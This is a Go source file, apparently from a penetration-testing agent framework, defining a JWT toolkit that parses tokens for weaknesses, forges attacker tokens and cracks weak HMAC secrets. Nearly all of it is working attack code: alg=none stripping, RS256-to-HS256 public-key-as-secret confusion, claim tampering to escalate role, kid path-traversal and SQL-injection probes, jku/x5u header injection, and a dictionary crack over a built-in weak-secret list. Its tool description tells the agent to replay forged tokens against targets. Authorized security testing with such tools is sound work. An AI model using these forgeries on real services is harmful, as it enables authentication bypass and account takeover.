package agent

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"hash"
	"os"
	"path/filepath"
	"strings"
	"time"

	actool "github.com/Autumn-27/norma/tool"
)

// Ported from Decepticon (github.com/BitterSecurity/Decepticon) tools/web/jwt.py,
// Apache-2.0. JWT parse / forge / crack toolkit for pentest agents: a research
// toolkit, not a production JWT library. Entirely offline — no network.

const (
	jwtToolName          = "jwt_toolkit"
	jwtMaxTokenBytes     = 8 << 10
	jwtMaxPEMBytes       = 16 << 10
	jwtMaxSecretBytes    = 4 << 10
	jwtMaxWordlist       = 200
	jwtMaxWordlistFile   = 1 << 20
	jwtMaxClaimsBytes    = 4 << 10
	jwtMaxRenderedBytes  = 24 << 10
	jwtDefaultHSAlphabet = "HS256"
)

// jwtToolkitHeader is the decoded JOSE header with the known attack-relevant fields
// surfaced. Raw extras are preserved so the agent sees exactly what the server
// produced.
type jwtToolkitHeader struct {
	Alg   string         `json:"alg"`
	Typ   string         `json:"typ,omitempty"`
	Kid   string         `json:"kid,omitempty"`
	Jku   string         `json:"jku,omitempty"`
	X5u   string         `json:"x5u,omitempty"`
	Extra map[string]any `json:"-"`
}

func jwtToolkitHeaderFromMap(data map[string]any) jwtToolkitHeader {
	h := jwtToolkitHeader{Alg: "none", Typ: "JWT"}
	if v, ok := data["alg"].(string); ok {
		h.Alg = v
	} else if data["alg"] != nil {
		h.Alg = fmt.Sprint(data["alg"])
	}
	if v, ok := data["typ"].(string); ok {
		h.Typ = v
	}
	if v, ok := data["kid"].(string); ok {
		h.Kid = v
	}
	if v, ok := data["jku"].(string); ok {
		h.Jku = v
	}
	if v, ok := data["x5u"].(string); ok {
		h.X5u = v
	}
	known := map[string]bool{"alg": true, "typ": true, "kid": true, "jku": true, "x5u": true}
	h.Extra = map[string]any{}
	for k, v := range data {
		if !known[k] {
			h.Extra[k] = v
		}
	}
	return h
}

// jwtToolkitClaims is the decoded token body. Registered claims surfaced, extras kept.
type jwtToolkitClaims struct {
	Iss   *string        `json:"iss,omitempty"`
	Sub   *string        `json:"sub,omitempty"`
	Aud   any            `json:"aud,omitempty"`
	Exp   *int64         `json:"exp,omitempty"`
	Nbf   *int64         `json:"nbf,omitempty"`
	Iat   *int64         `json:"iat,omitempty"`
	Jti   *string        `json:"jti,omitempty"`
	Extra map[string]any `json:"-"`
}

func jwtToolkitClaimsFromMap(data map[string]any) jwtToolkitClaims {
	var c jwtToolkitClaims
	known := map[string]bool{"iss": true, "sub": true, "aud": true, "exp": true, "nbf": true, "iat": true, "jti": true}
	if v, ok := data["iss"].(string); ok {
		c.Iss = &v
	}
	if v, ok := data["sub"].(string); ok {
		c.Sub = &v
	}
	c.Aud = data["aud"]
	if v, ok := data["exp"].(float64); ok {
		e := int64(v)
		c.Exp = &e
	}
	if v, ok := data["nbf"].(float64); ok {
		e := int64(v)
		c.Nbf = &e
	}
	if v, ok := data["iat"].(float64); ok {
		e := int64(v)
		c.Iat = &e
	}
	if v, ok := data["jti"].(string); ok {
		c.Jti = &v
	}
	c.Extra = map[string]any{}
	for k, v := range data {
		if !known[k] {
			c.Extra[k] = v
		}
	}
	return c
}

func (c jwtToolkitClaims) toMap() map[string]any {
	out := map[string]any{}
	if c.Iss != nil {
		out["iss"] = *c.Iss
	}
	if c.Sub != nil {
		out["sub"] = *c.Sub
	}
	if c.Aud != nil {
		out["aud"] = c.Aud
	}
	if c.Exp != nil {
		out["exp"] = *c.Exp
	}
	if c.Nbf != nil {
		out["nbf"] = *c.Nbf
	}
	if c.Iat != nil {
		out["iat"] = *c.Iat
	}
	if c.Jti != nil {
		out["jti"] = *c.Jti
	}
	for k, v := range c.Extra {
		out[k] = v
	}
	return out
}

// jwtToolkitToken is a parsed token: raw segments plus the findings the agent acts on.
type jwtToolkitToken struct {
	Header    jwtToolkitHeader
	Claims    jwtToolkitClaims
	Signature []byte
	Segments  [3]string
	Findings  []string `json:"findings,omitempty"`
	Alg       string   `json:"alg"`
	Expired   bool     `json:"expired"`
}

// jwtToolkitB64Decode accepts padded/unpadded base64url with slack for malformed
// tokens the agent is probing.
func jwtToolkitB64Decode(s string) ([]byte, error) {
	if s == "" {
		return []byte{}, nil
	}
	if pad := len(s) % 4; pad != 0 {
		s += strings.Repeat("=", 4-pad)
	}
	return base64.URLEncoding.DecodeString(s)
}

func jwtToolkitB64Encode(b []byte) string {
	return base64.RawURLEncoding.EncodeToString(b)
}

// jwtToolkitParse parses a JWT without verifying the signature. It always
// returns a token, even for malformed input — the caller reads Findings.
func jwtToolkitParse(raw string) *jwtToolkitToken {
	raw = strings.TrimSpace(raw)
	findings := []string{}
	parts := strings.Split(raw, ".")
	if len(parts) != 3 {
		findings = append(findings, fmt.Sprintf("malformed: expected 3 segments, got %d", len(parts)))
	}
	padded := make([]string, 3)
	copy(padded, parts)

	var headerMap, claimMap map[string]any
	decodeJSON := func(seg string, what string) map[string]any {
		if seg == "" {
			return map[string]any{}
		}
		b, err := jwtToolkitB64Decode(seg)
		if err != nil {
			findings = append(findings, what+" not valid base64url JSON")
			return map[string]any{}
		}
		m := map[string]any{}
		if err := json.Unmarshal(b, &m); err != nil {
			findings = append(findings, what+" not valid base64url JSON")
			return map[string]any{}
		}
		return m
	}
	headerMap = decodeJSON(padded[0], "header")
	claimMap = decodeJSON(padded[1], "body")

	sig := []byte{}
	if padded[2] != "" {
		b, err := jwtToolkitB64Decode(padded[2])
		if err != nil {
			findings = append(findings, "signature not valid base64url")
		} else {
			sig = b
		}
	}

	h := jwtToolkitHeaderFromMap(headerMap)
	c := jwtToolkitClaimsFromMap(claimMap)
	t := &jwtToolkitToken{
		Header: h, Claims: c, Signature: sig,
		Segments: [3]string{padded[0], padded[1], padded[2]},
		Alg:      h.Alg,
	}

	algLower := strings.ToLower(h.Alg)
	now := time.Now().Unix()
	expired := c.Exp != nil && *c.Exp < now

	if algLower == "none" {
		findings = append(findings, "alg=none — server MAY accept unsigned tokens (CVE class)")
	}
	if algLower == "hs256" && h.Jku != "" {
		findings = append(findings, "alg=HS256 with jku header — key confusion candidate")
	}
	if h.Kid != "" && (strings.Contains(h.Kid, "../") || strings.Contains(strings.ToLower(h.Kid), "%2f")) {
		findings = append(findings, "kid contains path traversal — file read / SQLi candidate")
	}
	if h.Jku != "" {
		findings = append(findings, "jku points at an attacker-influenced host — key confusion")
	}
	if h.X5u != "" {
		findings = append(findings, "x5u points at an attacker-influenced host — key confusion")
	}
	if expired {
		findings = append(findings, "token already expired — test whether server enforces exp")
	}
	if c.Exp == nil {
		findings = append(findings, "no exp claim — server MAY accept forever-valid tokens")
	}
	t.Findings = findings
	t.Expired = expired
	return t
}

// jwtToolkitSign returns the HMAC digest for the HS* family.
func jwtToolkitSign(alg string, key, msg []byte) ([]byte, error) {
	var h func() hash.Hash
	switch strings.ToUpper(alg) {
	case "HS256":
		h = sha256.New
	case "HS384":
		h = sha512.New384
	case "HS512":
		h = sha512.New
	default:
		return nil, fmt.Errorf("unsupported HMAC alg: %s — use none/HS256/HS384/HS512", alg)
	}
	mac := hmac.New(h, key)
	mac.Write(msg)
	return mac.Sum(nil), nil
}

// jwtToolkitForge builds a token with an arbitrary header/claims and algorithm,
// mirroring jwt.py forge_token. NONE strips the signature; HS* signs with the
// given secret.
func jwtToolkitForge(headerMap map[string]any, claimsMap map[string]any, alg, secret string) (string, error) {
	alg = strings.ToUpper(alg)
	if alg != "NONE" {
		if _, err := jwtToolkitSign(alg, nil, nil); err != nil {
			return "", err
		}
	}
	if headerMap == nil {
		headerMap = map[string]any{}
	}
	if alg == "NONE" {
		headerMap["alg"] = "none"
	} else {
		headerMap["alg"] = alg
	}
	if _, ok := headerMap["typ"]; !ok {
		headerMap["typ"] = "JWT"
	}
	if claimsMap == nil {
		claimsMap = map[string]any{}
	}

	hb, err := json.Marshal(headerMap)
	if err != nil {
		return "", err
	}
	cb, err := json.Marshal(claimsMap)
	if err != nil {
		return "", err
	}
	hSeg, cSeg := jwtToolkitB64Encode(hb), jwtToolkitB64Encode(cb)
	signingInput := hSeg + "." + cSeg

	if alg == "NONE" {
		return hSeg + "." + cSeg + ".", nil
	}
	if secret == "" {
		return "", errors.New("secret required for HMAC alg")
	}
	sig, err := jwtToolkitSign(alg, []byte(secret), []byte(signingInput))
	if err != nil {
		return "", err
	}
	return hSeg + "." + cSeg + "." + jwtToolkitB64Encode(sig), nil
}

// jwtToolkitVerify checks an HS* token against a candidate secret with
// constant-time comparison. Non-HMAC algs return false.
func jwtToolkitVerify(t *jwtToolkitToken, secret string) bool {
	alg := strings.ToUpper(t.Header.Alg)
	key := []byte(secret)
	signingInput := t.Segments[0] + "." + t.Segments[1]
	expected, err := jwtToolkitSign(alg, key, []byte(signingInput))
	if err != nil {
		return false
	}
	return hmac.Equal(expected, t.Signature)
}

// jwtToolkitWeakSecrets is the canonical weak-secret list (from jwt.py).
var jwtToolkitWeakSecrets = []string{
	"", "secret", "password", "admin", "changeme", "token", "jwt", "key",
	"your-256-bit-secret", "mysecret", "supersecret", "secretkey", "default",
	"test", "hello", "123456", "example",
}

// jwtToolkitCrack dictionary-attacks an HS* token over the candidate list.
func jwtToolkitCrack(t *jwtToolkitToken, candidates []string) (string, bool) {
	if strings.HasPrefix(strings.ToUpper(t.Header.Alg), "HS") == false {
		return "", false
	}
	for _, cand := range candidates {
		if jwtToolkitVerify(t, cand) {
			return cand, true
		}
	}
	return "", false
}

// ---- tool input/output ----

type jwtToolkitInput struct {
	Operation string `json:"operation"` // parse | forge | crack

	Token    string         `json:"token,omitempty"`
	Attack   string         `json:"attack,omitempty"` // none_attack | key_confusion | claim_tamper | kid_injection | jku_x5u
	PEM      string         `json:"pem,omitempty"`
	Secret   string         `json:"secret,omitempty"`
	Claims   map[string]any `json:"claims,omitempty"`
	Kid      string         `json:"kid,omitempty"`
	Jku      string         `json:"jku,omitempty"`
	X5u      string         `json:"x5u,omitempty"`
	Alg      string         `json:"alg,omitempty"`
	Wordlist []string       `json:"wordlist,omitempty"`
	WordFile string         `json:"wordlist_file,omitempty"`
}

func jwtToolkitValidate(in jwtToolkitInput) error {
	if len(in.Token) > jwtMaxTokenBytes {
		return fmt.Errorf("token exceeds %d byte limit", jwtMaxTokenBytes)
	}
	if len(in.PEM) > jwtMaxPEMBytes {
		return fmt.Errorf("pem exceeds %d byte limit", jwtMaxPEMBytes)
	}
	if len(in.Secret) > jwtMaxSecretBytes {
		return fmt.Errorf("secret exceeds %d byte limit", jwtMaxSecretBytes)
	}
	if in.Wordlist != nil {
		if len(in.Wordlist) > jwtMaxWordlist {
			return fmt.Errorf("wordlist has %d entries; maximum is %d", len(in.Wordlist), jwtMaxWordlist)
		}
		total := 0
		for _, w := range in.Wordlist {
			total += len(w)
		}
		if total > jwtMaxWordlistFile {
			return fmt.Errorf("wordlist exceeds %d byte limit", jwtMaxWordlistFile)
		}
	}
	if in.Claims != nil {
		if b, err := json.Marshal(in.Claims); err != nil || len(b) > jwtMaxClaimsBytes {
			return fmt.Errorf("claims exceed %d byte limit", jwtMaxClaimsBytes)
		}
	}
	switch in.Operation {
	case "parse":
		if strings.TrimSpace(in.Token) == "" {
			return errors.New("parse requires token")
		}
	case "forge":
		if strings.TrimSpace(in.Token) == "" && len(in.Claims) == 0 {
			return errors.New("forge requires token (as the base) or claims")
		}
		switch in.Attack {
		case "none_attack", "claim_tamper", "kid_injection", "jku_x5u", "key_confusion":
		default:
			return errors.New("forge requires attack: none_attack | key_confusion | claim_tamper | kid_injection | jku_x5u")
		}
		if in.Attack == "key_confusion" && strings.TrimSpace(in.PEM) == "" {
			return errors.New("key_confusion requires pem (the RSA/EC public key the server publishes)")
		}
	case "crack":
		if strings.TrimSpace(in.Token) == "" {
			return errors.New("crack requires token")
		}
		if in.Wordlist == nil && strings.TrimSpace(in.WordFile) == "" {
			return fmt.Errorf("crack requires wordlist (max %d entries) or wordlist_file", jwtMaxWordlist)
		}
	default:
		return errors.New("operation must be parse | forge | crack")
	}
	return nil
}

// jwtToolkitRunParse produces the parse result for one token.
func jwtToolkitRunParse(raw string) *jwtToolkitToken {
	return jwtToolkitParse(raw)
}

// jwtToolkitRunForge builds the forged token for the requested attack.
func jwtToolkitRunForge(in jwtToolkitInput) (map[string]any, error) {
	// Base header/claims: from the provided token when given, else defaults.
	var baseHeader map[string]any
	var baseClaims map[string]any
	if strings.TrimSpace(in.Token) != "" {
		base := jwtToolkitParse(in.Token)
		b, _ := json.Marshal(base.Header)
		_ = json.Unmarshal(b, &baseHeader)
		baseClaims = base.Claims.toMap()
		if baseHeader == nil {
			baseHeader = map[string]any{}
		}
	} else {
		baseHeader = map[string]any{}
		baseClaims = map[string]any{}
	}

	out := map[string]any{"attack": in.Attack}
	switch in.Attack {
	case "none_attack":
		tok, err := jwtToolkitForge(baseHeader, baseClaims, "none", "")
		if err != nil {
			return nil, err
		}
		out["forged_token"] = tok
		out["note"] = "alg=none unsigned token; replay it against the target and compare with the signed baseline (RawHTTP)"
	case "key_confusion":
		// RS→HS key confusion: the public-key PEM bytes ARE the HMAC secret.
		tok, err := jwtToolkitForge(baseHeader, baseClaims, "HS256", in.PEM)
		if err != nil {
			return nil, err
		}
		out["forged_token"] = tok
		out["note"] = "HS256 signature with the PEM bytes as HMAC secret (RS256→HS256 confusion); replay and compare responses"
	case "claim_tamper":
		merged := map[string]any{}
		for k, v := range baseClaims {
			merged[k] = v
		}
		for k, v := range in.Claims {
			merged[k] = v
		}
		alg := in.Alg
		if alg == "" {
			alg = "HS256"
		}
		tok, err := jwtToolkitForge(baseHeader, merged, alg, in.Secret)
		if err != nil {
			return nil, err
		}
		out["forged_token"] = tok
		if in.Secret == "" {
			out["note"] = "claims replaced with NO signature (unsigned variant); some parsers skip verification"
		}
	case "kid_injection":
		if in.Kid == "" {
			return nil, errors.New("kid_injection requires kid")
		}
		if in.Alg == "" {
			in.Alg = "HS256"
		}
		tok, err := jwtToolkitForge(baseHeader, baseClaims, in.Alg, in.Secret)
		if err != nil {
			return nil, err
		}
		// Rebuild the header segment with the injected kid.
		baseHeader["kid"] = in.Kid
		hb, _ := json.Marshal(baseHeader)
		cb, _ := json.Marshal(baseClaims)
		hSeg, cSeg := jwtToolkitB64Encode(hb), jwtToolkitB64Encode(cb)
		if in.Secret == "" {
			out["forged_token"] = hSeg + "." + cSeg + "."
		} else {
			sig, err := jwtToolkitSign(in.Alg, []byte(in.Secret), []byte(hSeg+"."+cSeg))
			if err != nil {
				return nil, err
			}
			out["forged_token"] = hSeg + "." + cSeg + "." + jwtToolkitB64Encode(sig)
		}
		_ = tok
		out["kid"] = in.Kid
		out["note"] = "kid header set verbatim — classic probes: path traversal (kid=../../dev/null) and SQLi payloads in kid"
	case "jku_x5u":
		field, val := "jku", in.Jku
		if val == "" {
			field, val = "x5u", in.X5u
		}
		if val == "" {
			return nil, errors.New("jku_x5u requires jku or x5u")
		}
		baseHeader[field] = val
		if in.Alg == "" {
			in.Alg = "HS256"
		}
		hb, _ := json.Marshal(baseHeader)
		cb, _ := json.Marshal(baseClaims)
		hSeg, cSeg := jwtToolkitB64Encode(hb), jwtToolkitB64Encode(cb)
		if in.Secret == "" {
			out["forged_token"] = hSeg + "." + cSeg + "."
		} else {
			sig, err := jwtToolkitSign(in.Alg, []byte(in.Secret), []byte(hSeg+"."+cSeg))
			if err != nil {
				return nil, err
			}
			out["forged_token"] = hSeg + "." + cSeg + "." + jwtToolkitB64Encode(sig)
		}
		out[field] = val
		out["note"] = field + " header set — if the server fetches keys from the header URL, host your own JWKS and re-sign (RawHTTP can serve it via the task proxy)"
	}
	return out, nil
}

// jwtToolkitRunCrack bounds and runs the dictionary attack.
func jwtToolkitRunCrack(in jwtToolkitInput) (map[string]any, error) {
	t := jwtToolkitParse(in.Token)
	upper := strings.ToUpper(t.Header.Alg)
	if upper != "HS256" && upper != "HS384" && upper != "HS512" {
		return nil, fmt.Errorf("crack only applies to HS* tokens; token alg is %s", t.Header.Alg)
	}
	candidates := in.Wordlist
	if in.Wordlist != nil && len(in.Wordlist) > jwtMaxWordlist {
		return nil, fmt.Errorf("wordlist has %d entries; maximum is %d", len(in.Wordlist), jwtMaxWordlist)
	}
	if strings.TrimSpace(in.WordFile) != "" {
		// Relative path inside the task workdir (absolute/traversal refused).
		if filepath.IsAbs(in.WordFile) || !filepath.IsLocal(in.WordFile) {
			return nil, errors.New("wordlist_file must be a relative path inside the task workspace")
		}
		b, err := os.ReadFile(in.WordFile)
		if err != nil {
			return nil, fmt.Errorf("wordlist_file unreadable: %w", err)
		}
		if len(b) > jwtMaxWordlistFile {
			return nil, fmt.Errorf("wordlist_file exceeds %d byte limit", jwtMaxWordlistFile)
		}
		lines := strings.Split(string(b), "\n")
		if len(lines) > jwtMaxWordlist {
			return nil, fmt.Errorf("wordlist_file has %d entries; maximum is %d (split your run)", len(lines), jwtMaxWordlist)
		}
		candidates = lines
	}
	if len(candidates) == 0 {
		return nil, fmt.Errorf("crack needs at least one candidate (max %d)", jwtMaxWordlist)
	}
	trimmed := make([]string, 0, len(candidates))
	for _, w := range candidates {
		trimmed = append(trimmed, strings.TrimRight(w, "\r"))
	}
	if secret, found := jwtToolkitCrack(t, trimmed); found {
		return map[string]any{"cracked": true, "secret": secret, "alg": t.Header.Alg}, nil
	}
	return map[string]any{
		"cracked": false, "alg": t.Header.Alg, "tried": len(trimmed),
		"note": "secret not in the candidate list — try a bigger dictionary via wordlist_file (bounded), or pivot: tamper claims and test whether the server even verifies",
	}, nil
}

func (t *ToolSet) jwtToolkit() actool.CoreTool {
	return readTool(jwtToolName,
		"Parse, forge and attack JWTs offline: decode arbitrary/malformed tokens with security findings (alg=none, kid/jku/x5u header-injection candidates, missing exp), forge attacker tokens (alg=none strip, RS256→HS256 public-key-as-secret confusion, claim tampering, kid path-traversal/SQLi probes, jku/x5u injection), and run a bounded HS256/384/512 dictionary crack. No network: replay forged tokens against the target yourself with RawHTTP or the probe tools, and compare responses. wordlist is capped at 200 entries per call.",
		obj(map[string]any{
			"operation": map[string]any{"type": "string", "enum": []any{"parse", "forge", "crack"}, "description": "parse (decode + findings), forge (build an attacker token), crack (bounded HS dictionary attack)"},
			"token":     str("the JWT to parse, use as forge base, or crack (required for parse/crack; forge takes token or claims)"),
			"attack":    map[string]any{"type": "string", "enum": []any{"none_attack", "key_confusion", "claim_tamper", "kid_injection", "jku_x5u"}, "description": "forge operation"},
			"pem":       str("the RSA/EC PUBLIC key PEM the server publishes (key_confusion uses its raw bytes as the HS256 secret)"),
			"secret":    str("HMAC secret for claim_tamper / kid_injection / jku_x5u re-signing; empty = unsigned variant"),
			"claims":    map[string]any{"type": "object", "description": "claims to add/replace in claim_tamper, e.g. {\"role\":\"admin\",\"user_id\":1}"},
			"kid":       str("kid header value to inject (verbatim; traversal/SQLi probe strings allowed)"),
			"jku":       str("jku header URL to inject"),
			"x5u":       str("x5u header URL to inject"),
			"alg":       map[string]any{"type": "string", "enum": []any{"HS256", "HS384", "HS512"}, "description": "HMAC alg for re-signing (default HS256)"},
			"wordlist": map[string]any{
				"type":        "array",
				"items":       map[string]any{"type": "string"},
				"maxItems":    jwtMaxWordlist,
				"description": "crack candidates (max 200)",
			},
			"wordlist_file": str("crack candidates from a relative file in the task workspace (max 200 lines, 1MB)"),
		}, "operation"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var input jwtToolkitInput
			if err := json.Unmarshal(in, &input); err != nil {
				return actool.Errorf(jwtToolName + ": invalid input"), nil
			}
			if err := jwtToolkitValidate(input); err != nil {
				return actool.Errorf(jwtToolName + ": " + err.Error()), nil
			}
			var out any
			var err error
			switch input.Operation {
			case "parse":
				out = jwtToolkitRunParse(input.Token)
			case "forge":
				out, err = jwtToolkitRunForge(input)
			case "crack":
				out, err = jwtToolkitRunCrack(input)
			}
			if err != nil {
				return actool.Errorf(jwtToolName + ": " + err.Error()), nil
			}
			b, err := json.Marshal(out)
			if err != nil {
				return actool.Errorf(jwtToolName + ": could not encode result"), nil
			}
			env := newDataEnvelope()
			rendered := env.intro() + "\n\n" + env.wrap(jwtToolName, string(b))
			if len(rendered) > jwtMaxRenderedBytes {
				summary, _ := json.Marshal(map[string]any{"truncated": true, "byte_size": len(b), "reason": "result exceeds the safe agent output size"})
				return actool.Text(env.intro() + "\n\n" + env.wrap(jwtToolName+"_status", string(summary))), nil
			}
			return actool.Text(rendered), nil
		})
}
